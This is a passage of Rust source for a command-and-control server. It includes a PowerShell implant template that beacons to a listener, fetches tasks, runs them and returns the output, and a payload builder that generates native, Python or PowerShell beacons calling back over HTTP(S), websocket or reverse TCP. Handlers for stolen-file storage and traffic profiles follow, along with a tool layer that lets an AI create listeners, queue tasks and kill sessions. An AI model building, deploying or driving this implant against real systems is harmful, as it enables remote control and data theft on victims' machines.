            throw "unsupported task type: $TaskType"
        }
    } catch {
        $ErrorOutput = [string]$_
        $ExitCode = -1
    }
    return @{
        task_id = $TaskId
        status = $(if ($ExitCode -eq 0) { 'success' } else { 'failed' })
        result = @{
            stdout = $Output
            stderr = $ErrorOutput
            returncode = $ExitCode
        }
        duration_ms = [int]((Get-Date) - $Started).TotalMilliseconds
    }
}

while ($true) {
    try {
        $Body = @{
            implant_uuid = $ImplantId
            hostname = $env:COMPUTERNAME
            username = $env:USERNAME
            os = 'windows'
            arch = $env:PROCESSOR_ARCHITECTURE
            pid = $PID
            process_name = 'powershell.exe'
            sleep_seconds = 5
        }
        $Checked = Invoke-BeaconJson -Method Post -Uri $CheckIn -Body $Body
        $SessionId = [string]$Checked.session_id
        $Task = $Checked.task
        while ($null -ne $Task) {
            $Report = Invoke-BeaconTask -Task $Task
            Invoke-BeaconJson -Method Post -Uri $ResultUrl -Body $Report | Out-Null
            $Query = '?session_id=' + [uri]::EscapeDataString($SessionId)
            $Tasks = (Invoke-BeaconJson -Method Get -Uri ($TasksUrl + $Query)).tasks
            $Task = if ($null -ne $Tasks -and $Tasks.Count -gt 0) { $Tasks[0] } else { $null }
        }
        Start-Sleep -Seconds 5
    } catch {
        Write-Output "beacon error: $_"
        Start-Sleep -Seconds 10
    }
}
"#;
    template
        .replace("__ENDPOINT__", &powershell_quote(endpoint))
        .replace("__TASKS__", &powershell_quote(tasks_url))
        .replace("__RESULT__", &powershell_quote(result_url))
        .replace("__FILE__", &powershell_quote(file_url))
        .replace("__TOKEN__", &powershell_quote(token))
}

async fn payload_build(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let listener_id = required(&payload, "listener_id")?;
    let row = authorize_listener_row(&state, &authenticated, &listener_id).await?;
    let token = listener_implant_token(&state, &row).await?;
    let target_os = text(&payload, "os");
    let arch = text(&payload, "arch");
    let target_os = if target_os.is_empty() {
        "linux".into()
    } else {
        target_os
    };
    let arch = if arch.is_empty() {
        "x86_64".into()
    } else {
        arch
    };
    if !matches!(target_os.as_str(), "linux" | "windows" | "darwin" | "macos") {
        return Err(ApiError::BadRequest("unsupported target os".into()));
    }
    if !matches!(
        arch.as_str(),
        "x86_64" | "amd64" | "aarch64" | "arm64" | "x86"
    ) {
        return Err(ApiError::BadRequest("unsupported target arch".into()));
    }
    let requested_format = text(&payload, "format").to_ascii_lowercase();
    let native = matches!(
        requested_format.as_str(),
        "native" | "rust" | "binary" | "auto"
    );
    let script_format = match requested_format.as_str() {
        "" | "script" | "bootstrap" | "python" | "powershell" => {
            if matches!(requested_format.as_str(), "python" | "powershell") {
                requested_format.clone()
            } else if target_os == "windows" {
                "powershell".to_owned()
            } else {
                "python".to_owned()
            }
        }
        _ if native => String::new(),
        _ => {
            return Err(ApiError::BadRequest(
                "unsupported payload format; use native, python, or powershell".into(),
            ));
        }
    };
    let payload_id = new_id("beacon");
    let extension = if native {
        if target_os == "windows" { "exe" } else { "bin" }
    } else if script_format == "powershell" {
        "ps1"
    } else {
        "py"
    };
    let filename = format!("{payload_id}_{target_os}_{arch}.{extension}");
    let host = resolve_beacon_dial_host(
        &row,
        payload
            .get("host")
            .and_then(Value::as_str)
            .unwrap_or_default(),
    );
    let port = row.get::<i64, _>("bind_port");
    let listener_type = row.get::<String, _>("type");
    let scheme = if listener_type.contains("https") {
        "https"
    } else {
        "http"
    };
    let config: Value =
        serde_json::from_str(&row.get::<String, _>("config_json")).unwrap_or_else(|_| json!({}));
    let checkin_path = validate_route_path(&configured_path(
        &config,
        "beacon_check_in_path",
        "/check_in",
    ))?;
    let tasks_path = validate_route_path(&configured_path(&config, "beacon_tasks_path", "/tasks"))?;
    let result_path =
        validate_route_path(&configured_path(&config, "beacon_result_path", "/result"))?;
    let upload_path =
        validate_route_path(&configured_path(&config, "beacon_upload_path", "/upload"))?;
    let file_path = validate_route_path(&configured_path(&config, "beacon_file_path", "/file/"))?;
    let endpoint = format!("{scheme}://{host}:{port}{checkin_path}");
    let tasks_url = format!("{scheme}://{host}:{port}{tasks_path}");
    let result_url = format!("{scheme}://{host}:{port}{result_path}");
    let upload_url = format!("{scheme}://{host}:{port}{upload_path}");
    let file_url = format!(
        "{scheme}://{host}:{port}{}/",
        file_path.trim_end_matches('/')
    );
    let ws_path = validate_route_path(&configured_path(
        &config,
        "beacon_ws_path",
        if checkin_path == "/check_in" {
            "/ws"
        } else {
            &checkin_path
        },
    ))?;
    let websocket = listener_type == "websocket";
    let tcp = listener_type == "tcp_reverse";
    let ws_url = if websocket {
        format!("ws://{host}:{port}{ws_path}")
    } else {
        String::new()
    };
    let tcp_addr = if tcp {
        format!("{host}:{port}")
    } else {
        String::new()
    };
    let transport = if tcp {
        "tcp"
    } else if websocket {
        "ws"
    } else {
        "http"
    };
    let transport_metadata = if tcp {
        "tcp_beacon"
    } else if websocket {
        "websocket"
    } else if scheme == "https" {
        "https_beacon"
    } else {
        "http_beacon"
    };
    let directory = payload_dir(&state);
    tokio::fs::create_dir_all(&directory)
        .await
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    let path = directory.join(&filename);
    let artifact_format = if native {
        let encryption_key = listener_encryption_key(&state, &listener_id, &row).await?;
        let sleep_seconds = payload
            .get("sleep_seconds")
            .and_then(Value::as_u64)
            .unwrap_or(5)
            .max(1);
        let jitter_percent = payload
            .get("jitter_percent")
            .and_then(Value::as_u64)
            .unwrap_or(0)
            .min(100);
        let target = native_target_triple(&target_os, &arch)?;
        let source = render_native_beacon(NativeBeaconConfig {
            endpoint: &endpoint,
            tasks_url: &tasks_url,
            result_url: &result_url,
            file_url: &file_url,
            ws_url: &ws_url,
            tcp_addr: &tcp_addr,
            transport,
            transport_metadata,
            token: &token,
            encryption_key: &encryption_key,
            sleep_seconds,
            jitter_percent,
        });
        let output_dir = directory.clone();
        let build_id = payload_id.clone();
        let target_os_owned = target_os.clone();
        let bytes = tokio::task::spawn_blocking(move || {
            build_native_beacon(&source, &target_os_owned, target, &output_dir, &build_id)
        })
        .await
        .map_err(|error| {
            ApiError::Internal(format!("native payload build task failed: {error}"))
        })??;
        crate::atomic_fs::write_atomic_async(path.clone(), bytes, false)
            .await
            .map_err(|error| ApiError::Internal(error.to_string()))?;
        "rust-native"
    } else {
        let artifact = if script_format == "powershell" {
            powershell_beacon_script(&endpoint, &tasks_url, &result_url, &file_url, &token)
        } else {
            python_beacon_script(&endpoint, &tasks_url, &result_url, &file_url, &token)
        };
        crate::atomic_fs::write_atomic_async(path.clone(), artifact.into_bytes(), false)
            .await
            .map_err(|error| ApiError::Internal(error.to_string()))?;
        script_format.as_str()
    };
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = if target_os == "windows" { 0o600 } else { 0o700 };
        tokio::fs::set_permissions(&path, std::fs::Permissions::from_mode(mode))
            .await
            .map_err(|error| ApiError::Internal(error.to_string()))?;
    }
    sqlx::query(
        "INSERT INTO c2_payload_artifacts (filename, payload_id, listener_id, owner_user_id, created_at) VALUES (?, ?, ?, ?, ?)",
    )
    .bind(&filename)
    .bind(&payload_id)
    .bind(&listener_id)
    .bind(&authenticated.0.user.id)
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(Json(json!({
        "payload": {
            "payload_id": payload_id,
            "listener_id": listener_id,
            "output_path": directory.join(&filename).to_string_lossy(),
            "filename": filename,
            "os": target_os,
            "arch": arch,
            "format": artifact_format,
            "upload_url": upload_url,
        }
    })))
}

async fn payload_download(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Response, ApiError> {
    if id.contains("..") || id.contains('/') || id.contains('\\') {
        return Err(ApiError::BadRequest("invalid payload id".into()));
    }
    let listener_id = sqlx::query_scalar::<_, String>(
        "SELECT listener_id FROM c2_payload_artifacts WHERE filename = ?",
    )
    .bind(&id)
    .fetch_optional(state.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("payload not found".into()))?;
    authorize_listener_row(&state, &authenticated, &listener_id).await?;
    let bytes = tokio::fs::read(payload_dir(&state).join(&id))
        .await
        .map_err(|_| ApiError::NotFound("payload file not found".into()))?;
    let mut response = Response::new(Body::from(bytes));
    response.headers_mut().insert(
        header::CONTENT_DISPOSITION,
        HeaderValue::from_str(&format!("attachment; filename=\"{id}\""))
            .map_err(|error| ApiError::Internal(error.to_string()))?,
    );
    Ok(response)
}

async fn list_events(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(params): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let paginated = params.contains_key("page") || params.contains_key("page_size");
    let page = params
        .get("page")
        .and_then(|value| value.parse::<i64>().ok())
        .filter(|value| *value > 0)
        .unwrap_or(1);
    let page_size = params
        .get("page_size")
        .and_then(|value| value.parse::<i64>().ok())
        .filter(|value| *value > 0)
        .unwrap_or(10)
        .clamp(1, 100);
    let limit = if paginated {
        page_size
    } else {
        let requested = params
            .get("limit")
            .and_then(|value| value.parse::<i64>().ok())
            .filter(|value| *value > 0)
            .unwrap_or(200);
        if requested > 1000 { 200 } else { requested }
    };
    let offset = if paginated {
        (page - 1) * page_size
    } else {
        0
    };

    let mut event_query = QueryBuilder::<Sqlite>::new(
        "SELECT id, level, category, session_id, task_id, message, data_json, created_at \
         FROM c2_events",
    );
    push_c2_event_where(&mut event_query, &params, &authenticated);
    event_query.push(" ORDER BY created_at DESC LIMIT ");
    event_query.push_bind(limit);
    event_query.push(" OFFSET ");
    event_query.push_bind(offset);
    let rows = event_query
        .build()
        .fetch_all(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    let events = rows.iter().map(event_json).collect::<Vec<_>>();
    if !paginated {
        return Ok(Json(json!({ "events": events })));
    }

    let mut total_query = QueryBuilder::<Sqlite>::new("SELECT COUNT(*) FROM c2_events");
    push_c2_event_where(&mut total_query, &params, &authenticated);
    let total = total_query
        .build_query_scalar::<i64>()
        .fetch_one(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;

    let mut level_query =
        QueryBuilder::<Sqlite>::new("SELECT level, COUNT(*) AS count FROM c2_events");
    push_c2_event_where(&mut level_query, &params, &authenticated);
    level_query.push(" GROUP BY level");
    let level_rows = level_query
        .build()
        .fetch_all(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    let mut level_counts = serde_json::Map::new();
    for level in ["info", "warn", "critical"] {
        level_counts.insert(level.to_owned(), json!(0));
    }
    for row in level_rows {
        let level: String = row.get("level");
        let count: i64 = row.get("count");
        level_counts.insert(level, json!(count));
    }

    Ok(Json(json!({
        "events": events,
        "total": total,
        "level_counts": level_counts,
        "page": page,
        "page_size": page_size,
    })))
}

async fn delete_events(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let mut deleted = 0_u64;
    for id in string_ids(&payload)? {
        let row = sqlx::query("SELECT session_id, task_id FROM c2_events WHERE id = ?")
            .bind(&id)
            .fetch_optional(state.db.pool())
            .await
            .map_err(DatabaseError::from)?;
        let Some(row) = row else {
            continue;
        };
        if authenticated.0.scope != "all" {
            let session_id = row
                .try_get::<Option<String>, _>("session_id")
                .ok()
                .flatten()
                .filter(|value| !value.is_empty());
            let task_id = row
                .try_get::<Option<String>, _>("task_id")
                .ok()
                .flatten()
                .filter(|value| !value.is_empty());
            let allowed = if let Some(session_id) = session_id {
                authorize_session_row(&state, &authenticated, &session_id)
                    .await
                    .is_ok()
            } else if let Some(task_id) = task_id {
                authorize_task_row(&state, &authenticated, &task_id)
                    .await
                    .is_ok()
            } else {
                false
            };
            if !allowed {
                return Err(ApiError::Forbidden(
                    "event is outside the caller scope".into(),
                ));
            }
        }
        deleted += sqlx::query("DELETE FROM c2_events WHERE id = ?")
            .bind(id)
            .execute(state.db.pool())
            .await
            .map_err(DatabaseError::from)?
            .rows_affected();
    }
    Ok(Json(json!({ "deleted": deleted })))
}

async fn stream_events(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Response, ApiError> {
    let session_filter = query.get("session_id").cloned().unwrap_or_default();
    let category_filter = query.get("category").cloned().unwrap_or_default();
    let level_filters = query
        .get("level")
        .map(|value| {
            value
                .split(',')
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .map(str::to_owned)
                .collect::<HashSet<_>>()
        })
        .unwrap_or_default();

    let (tx, rx) = mpsc::channel::<Result<String, Infallible>>(32);
    tokio::spawn(async move {
        if tx.send(Ok(": connected\n\n".to_owned())).await.is_err() {
            return;
        }
        let mut seen = HashSet::new();
        let mut heartbeat = tokio::time::Instant::now();
        let deadline = tokio::time::Instant::now() + Duration::from_secs(120);
        loop {
            if tokio::time::Instant::now() >= deadline || tx.is_closed() {
                break;
            }
            let rows = sqlx::query(
                "SELECT id, level, category, session_id, task_id, message, data_json, created_at FROM c2_events WHERE (? = '' OR session_id = ?) AND (? = '' OR category = ?) ORDER BY created_at DESC, rowid DESC LIMIT 200",
            )
            .bind(&session_filter)
            .bind(&session_filter)
            .bind(&category_filter)
            .bind(&category_filter)
            .fetch_all(state.db.pool())
            .await;
            match rows {
                Ok(rows) => {
                    let mut fresh = Vec::new();
                    for row in rows.into_iter().rev() {
                        let id = row.get::<String, _>("id");
                        if !seen.insert(id.clone()) {
                            continue;
                        }
                        let level = row.get::<String, _>("level");
                        if !level_filters.is_empty() && !level_filters.contains(&level) {
                            continue;
                        }
                        if authorize_event_row(&state, &authenticated, &row)
                            .await
                            .is_ok()
                        {
                            fresh.push(row);
                        }
                    }
                    for row in fresh {
                        let id = row.get::<String, _>("id");
                        let frame = format!("id: {id}\ndata: {}\n\n", event_json(&row));
                        if tx.send(Ok(frame)).await.is_err() {
                            return;
                        }
                    }
                }
                Err(_) => break,
            }
            if heartbeat.elapsed() >= Duration::from_secs(15) {
                if tx.send(Ok(": keep-alive\n\n".to_owned())).await.is_err() {
                    return;
                }
                heartbeat = tokio::time::Instant::now();
            }
            tokio::time::sleep(Duration::from_millis(400)).await;
        }
    });
    Response::builder()
        .status(StatusCode::OK)
        .header(header::CONTENT_TYPE, "text/event-stream")
        .header(header::CACHE_CONTROL, "no-store")
        .header("x-accel-buffering", "no")
        .body(Body::from_stream(ReceiverStream::new(rx)))
        .map_err(|_| ApiError::Internal("failed to build event stream".into()))
}

async fn authorize_event_row(
    state: &AppState,
    authenticated: &Authenticated,
    row: &sqlx::sqlite::SqliteRow,
) -> Result<(), ApiError> {
    if authenticated.0.scope == "all" {
        return Ok(());
    }
    if let Some(session_id) = row
        .try_get::<Option<String>, _>("session_id")
        .ok()
        .flatten()
        .filter(|value| !value.is_empty())
    {
        authorize_session_row(state, authenticated, &session_id).await?;
        return Ok(());
    }
    if let Some(task_id) = row
        .try_get::<Option<String>, _>("task_id")
        .ok()
        .flatten()
        .filter(|value| !value.is_empty())
    {
        authorize_task_row(state, authenticated, &task_id).await?;
        return Ok(());
    }
    Err(ApiError::Forbidden(
        "event is outside the caller scope".into(),
    ))
}

async fn list_profiles(
    State(state): State<AppState>,
    _authenticated: Authenticated,
) -> Result<Json<Value>, ApiError> {
    let rows = sqlx::query(
        "SELECT id, name, user_agent, uris_json, request_headers_json, response_headers_json, body_template, jitter_min_ms, jitter_max_ms, created_at FROM c2_profiles ORDER BY created_at DESC",
    )
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(Json(
        json!({ "profiles": rows.iter().map(profile_json).collect::<Vec<_>>() }),
    ))
}

async fn profile_row(state: &AppState, id: &str) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    sqlx::query(
        "SELECT id, name, user_agent, uris_json, request_headers_json, response_headers_json, body_template, jitter_min_ms, jitter_max_ms, created_at FROM c2_profiles WHERE id = ?",
    )
    .bind(id)
    .fetch_optional(state.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("profile not found".into()))
}

async fn get_profile(
    State(state): State<AppState>,
    _authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = profile_row(&state, &id).await?;
    Ok(Json(json!({ "profile": profile_json(&row) })))
}

type ProfileFields = (String, String, String, String, String, i64, i64);

fn profile_fields(payload: &Value) -> Result<ProfileFields, ApiError> {
    let name = required(payload, "name")?;
    let min = payload
        .get("jitter_min_ms")
        .and_then(Value::as_i64)
        .unwrap_or(0);
    let max = payload
        .get("jitter_max_ms")
        .and_then(Value::as_i64)
        .unwrap_or(min);
    if min < 0 || max < min {
        return Err(ApiError::BadRequest(
            "Jitter must satisfy 0 <= min <= max".into(),
        ));
    }
    Ok((
        name,
        payload
            .get("user_agent")
            .and_then(Value::as_str)
            .unwrap_or_default()
            .to_owned(),
        payload
            .get("uris")
            .cloned()
            .unwrap_or_else(|| json!([]))
            .to_string(),
        payload
            .get("request_headers")
            .map(|value| value.to_string())
            .unwrap_or_default(),
        payload
            .get("response_headers")
            .map(|value| value.to_string())
            .unwrap_or_default(),
        min,
        max,
    ))
}

async fn create_profile(
    State(state): State<AppState>,
    _authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let (name, user_agent, uris, request_headers, response_headers, min, max) =
        profile_fields(&payload)?;
    let id = new_id("p");
    sqlx::query(
        "INSERT INTO c2_profiles (id, name, user_agent, uris_json, request_headers_json, response_headers_json, body_template, jitter_min_ms, jitter_max_ms, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
    )
    .bind(&id)
    .bind(name)
    .bind(user_agent)
    .bind(uris)
    .bind(request_headers)
    .bind(response_headers)
    .bind(payload.get("body_template").and_then(Value::as_str).unwrap_or_default())
    .bind(min)
    .bind(max)
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let row = profile_row(&state, &id).await?;
    Ok(Json(json!({ "profile": profile_json(&row) })))
}

async fn update_profile(
    State(state): State<AppState>,
    _authenticated: Authenticated,
    Path(id): Path<String>,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    profile_row(&state, &id).await?;
    let (name, user_agent, uris, request_headers, response_headers, min, max) =
        profile_fields(&payload)?;
    sqlx::query(
        "UPDATE c2_profiles SET name = ?, user_agent = ?, uris_json = ?, request_headers_json = ?, response_headers_json = ?, body_template = ?, jitter_min_ms = ?, jitter_max_ms = ? WHERE id = ?",
    )
    .bind(name)
    .bind(user_agent)
    .bind(uris)
    .bind(request_headers)
    .bind(response_headers)
    .bind(payload.get("body_template").and_then(Value::as_str).unwrap_or_default())
    .bind(min)
    .bind(max)
    .bind(&id)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let row = profile_row(&state, &id).await?;
    Ok(Json(json!({ "profile": profile_json(&row) })))
}

async fn delete_profile(
    State(state): State<AppState>,
    _authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    profile_row(&state, &id).await?;
    sqlx::query("DELETE FROM c2_profiles WHERE id = ?")
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "deleted": true })))
}

async fn upload_file(
    State(state): State<AppState>,
    authenticated: Authenticated,
    mut multipart: Multipart,
) -> Result<Json<Value>, ApiError> {
    let mut session_id = String::new();
    let mut remote_path = String::new();
    let mut content = Vec::new();
    let mut filename = String::new();
    let mut has_file = false;
    while let Some(field) = multipart
        .next_field()
        .await
        .map_err(|error| ApiError::BadRequest(error.to_string()))?
    {
        let name = field.name().unwrap_or_default().to_owned();
        match name.as_str() {
            "session_id" => {
                session_id = field
                    .text()
                    .await
                    .map_err(|error| ApiError::BadRequest(error.to_string()))?
                    .trim()
                    .to_owned();
            }
            "remote_path" => {
                remote_path = field
                    .text()
                    .await
                    .map_err(|error| ApiError::BadRequest(error.to_string()))?
                    .trim()
                    .to_owned();
            }
            "file" => {
                filename = field
                    .file_name()
                    .filter(|value| !value.is_empty())
                    .unwrap_or("upload.bin")
                    .to_owned();
                content = field
                    .bytes()
                    .await
                    .map_err(|error| ApiError::BadRequest(error.to_string()))?
                    .to_vec();
                has_file = true;
            }
            _ => {}
        }
    }
    if session_id.is_empty() || remote_path.is_empty() {
        return Err(ApiError::BadRequest(
            "session_id and remote_path required".into(),
        ));
    }
    if !has_file {
        return Err(ApiError::BadRequest("file field required".into()));
    }
    authorize_session_row(&state, &authenticated, &session_id).await?;
    let id = new_id("f");
    let directory = payload_dir(&state).join("downstream");
    tokio::fs::create_dir_all(&directory)
        .await
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    let local_path = directory.join(format!("{id}.bin"));
    let hash = hex::encode(Sha256::digest(&content));
    let size_bytes = content.len() as i64;
    let response_size = content.len();
    crate::atomic_fs::write_atomic_async(local_path.clone(), content, false)
        .await
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    if let Err(error) = sqlx::query(
        "INSERT INTO c2_files (id, session_id, direction, remote_path, local_path, size_bytes, sha256, created_at) VALUES (?, ?, 'upload', ?, ?, ?, ?, ?)",
    )
    .bind(&id)
    .bind(&session_id)
    .bind(&remote_path)
    .bind(local_path.to_string_lossy())
    .bind(size_bytes)
    .bind(hash)
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await
    {
        let _ = tokio::fs::remove_file(&local_path).await;
        return Err(DatabaseError::from(error).into());
    }
    let row = sqlx::query(
        "SELECT id, session_id, task_id, direction, remote_path, local_path, size_bytes, sha256, created_at FROM c2_files WHERE id = ?",
    )
    .bind(&id)
    .fetch_one(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(Json(json!({
        "file_id": id,
        "size": response_size,
        "filename": filename,
        "remote_path": remote_path,
        "file": file_json(&row),
    })))
}

async fn list_files(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let session_id = query.get("session_id").map(String::as_str).unwrap_or("");
    if session_id.is_empty() {
        return Err(ApiError::BadRequest("session_id required".into()));
    }
    authorize_session_row(&state, &authenticated, session_id).await?;
    let rows = sqlx::query(
        "SELECT id, session_id, task_id, direction, remote_path, local_path, size_bytes, sha256, created_at FROM c2_files WHERE session_id = ? ORDER BY created_at DESC",
    )
    .bind(session_id)
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(Json(
        json!({ "files": rows.iter().map(file_json).collect::<Vec<_>>() }),
    ))
}

async fn download_result_file(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Response, ApiError> {
    let row = authorize_task_row(&state, &authenticated, &id).await?;
    let path = row
        .try_get::<Option<String>, _>("result_blob_path")
        .ok()
        .flatten()
        .ok_or_else(|| ApiError::NotFound("result file not found".into()))?;
    let bytes = tokio::fs::read(&path)
        .await
        .map_err(|_| ApiError::NotFound("result file not found".into()))?;
    let mut response = Response::new(Body::from(bytes));
    response.headers_mut().insert(
        header::CONTENT_DISPOSITION,
        HeaderValue::from_static("attachment; filename=\"result.bin\""),
    );
    Ok(response.into_response())
}

fn require_tool_permission(
    session: &crate::auth::Session,
    permission: &str,
) -> Result<(), ApiError> {
    if session.has_permission(permission) {
        Ok(())
    } else {
        Err(ApiError::Forbidden(format!(
            "missing permission: {permission}"
        )))
    }
}

fn tool_action(arguments: &Value) -> String {
    text(arguments, "action").to_ascii_lowercase()
}

fn merge_nested_payload(arguments: &Value) -> Value {
    let mut merged = arguments.as_object().cloned().unwrap_or_default();
    if let Some(Value::Object(nested)) = arguments.get("payload") {
        for (key, value) in nested {
            merged.entry(key.clone()).or_insert_with(|| value.clone());
        }
    }
    if let Some(Value::Object(nested)) = arguments.get("options") {
        for (key, value) in nested {
            merged.entry(key.clone()).or_insert_with(|| value.clone());
        }
    }
    Value::Object(merged)
}

pub(crate) async fn execute_tool(
    state: &AppState,
    session: crate::auth::Session,
    name: &str,
    arguments: &Value,
    conversation_id: &str,
) -> Result<Value, ApiError> {
    if !c2_enabled(state) {
        return Err(ApiError::ServiceUnavailable("c2_disabled".into()));
    }
    let authenticated = Authenticated(session);
    let state_for_call = state.clone();
    match name {
        "c2_listener" => {
            let action = tool_action(arguments);
            match action.as_str() {
                "list" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    let mut query = HashMap::new();
                    let project_id = text(arguments, "project_id");
                    if !project_id.is_empty() {
                        query.insert("project_id".to_owned(), project_id);
                    }
                    list_listeners(State(state_for_call), authenticated, Query(query))
                        .await
                        .map(|response| response.0)
                }
                "get" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    let id = required(arguments, "listener_id")?;
                    get_listener(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                "create" => {
                    require_tool_permission(&authenticated.0, "c2:write")?;
                    let mut payload = arguments.clone();
                    if let Some(object) = payload.as_object_mut() {
                        object.remove("action");
                    }
                    if let Some(callback) = payload
                        .get("callback_host")
                        .and_then(Value::as_str)
                        .map(str::trim)
                        .filter(|value| !value.is_empty())
                        .map(str::to_owned)
                    {
                        if !payload["config"].is_object() {
                            payload["config"] = json!({});
                        }
                        payload["config"]["callback_host"] = json!(callback);
                    }
                    create_listener(State(state_for_call), authenticated, Json(payload))
                        .await
                        .map(|response| response.0)
                }
                "update" => {
                    require_tool_permission(&authenticated.0, "c2:write")?;
                    let id = required(arguments, "listener_id")?;
                    let mut payload = arguments.clone();
                    if let Some(object) = payload.as_object_mut() {
                        object.remove("action");
                        object.remove("listener_id");
                    }
                    if let Some(callback) = payload
                        .get("callback_host")
                        .and_then(Value::as_str)
                        .map(str::trim)
                        .filter(|value| !value.is_empty())
                        .map(str::to_owned)
                    {
                        if !payload["config"].is_object() {
                            if let Ok(current) = listener_row(state, &id).await {
                                let config: Value =
                                    serde_json::from_str(&current.get::<String, _>("config_json"))
                                        .unwrap_or_else(|_| json!({}));
                                payload["config"] = config;
                            } else {
                                payload["config"] = json!({});
                            }
                        }
                        payload["config"]["callback_host"] = json!(callback);
                    }
                    update_listener(
                        State(state_for_call),
                        authenticated,
                        Path(id),
                        Json(payload),
                    )
                    .await
                    .map(|response| response.0)
                }
                "start" => {
                    require_tool_permission(&authenticated.0, "c2:write")?;
                    let id = required(arguments, "listener_id")?;
                    start_listener(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                "stop" => {
                    require_tool_permission(&authenticated.0, "c2:write")?;
                    let id = required(arguments, "listener_id")?;
                    stop_listener(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                "delete" => {
                    require_tool_permission(&authenticated.0, "c2:delete")?;
                    let id = required(arguments, "listener_id")?;
                    delete_listener(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                other => Err(ApiError::BadRequest(format!(
                    "unknown c2_listener action: {other}"
                ))),
            }
        }
        "c2_session" => {
            let action = tool_action(arguments);
            match action.as_str() {
                "list" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    let mut query = HashMap::new();
                    for key in ["listener_id", "status", "os", "search", "limit"] {
                        let value = text(arguments, key);
                        if !value.is_empty() {
                            query.insert(key.to_owned(), value);
                        }
                    }
                    if arguments
                        .get("suspicious")
                        .and_then(Value::as_bool)
                        .unwrap_or(false)
                    {
                        query.insert("suspicious".to_owned(), "true".to_owned());
                    }
                    list_sessions(State(state_for_call), authenticated, Query(query))
                        .await
                        .map(|response| response.0)
                }
                "get" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    let id = required(arguments, "session_id")?;
                    get_session(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                "set_sleep" => {
                    require_tool_permission(&authenticated.0, "c2:write")?;
                    let id = required(arguments, "session_id")?;
                    let payload = json!({
                        "sleep_seconds": arguments.get("sleep_seconds").cloned().unwrap_or(json!(0)),
                        "jitter_percent": arguments.get("jitter_percent").cloned().unwrap_or(json!(-1)),
                    });
                    set_sleep(
                        State(state_for_call),
                        authenticated,
                        Path(id),
                        Json(payload),
                    )
                    .await
                    .map(|response| response.0)
                }
                "kill" => {
                    require_tool_permission(&authenticated.0, "c2:write")?;
                    let id = required(arguments, "session_id")?;
                    authorize_session_row(state, &authenticated, &id).await?;
                    let task_id = enqueue_task_row(
                        state,
                        &id,
                        "exit",
                        json!({}),
                        "ai",
                        (!conversation_id.is_empty()).then(|| conversation_id.to_owned()),
                    )
                    .await?;
                    emit_event(
                        state,
                        "warn",
                        "task",
                        Some(&id),
                        Some(&task_id),
                        "exit task queued",
                        json!({"task_type": "exit"}),
                    )
                    .await;
                    let row = task_row(state, &task_id).await?;
                    Ok(json!({ "task": task_json(&row), "session_id": id }))
                }
                "delete" => {
                    require_tool_permission(&authenticated.0, "c2:delete")?;
                    let id = required(arguments, "session_id")?;
                    delete_session(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                "delete_batch" => {
                    require_tool_permission(&authenticated.0, "c2:delete")?;
                    let ids = arguments
                        .get("session_ids")
                        .cloned()
                        .unwrap_or_else(|| json!([]));
                    delete_sessions(
                        State(state_for_call),
                        authenticated,
                        Json(json!({ "ids": ids })),
                    )
                    .await
                    .map(|response| response.0)
                }
                other => Err(ApiError::BadRequest(format!(
                    "unknown c2_session action: {other}"
                ))),
            }
        }
        "c2_task" => {
            let action = tool_action(arguments);
            if action == "list" {
                require_tool_permission(&authenticated.0, "c2:read")?;
                let mut query = HashMap::new();
                for key in ["session_id", "status", "limit", "page_size"] {
                    let value = text(arguments, key);
                    if !value.is_empty() {
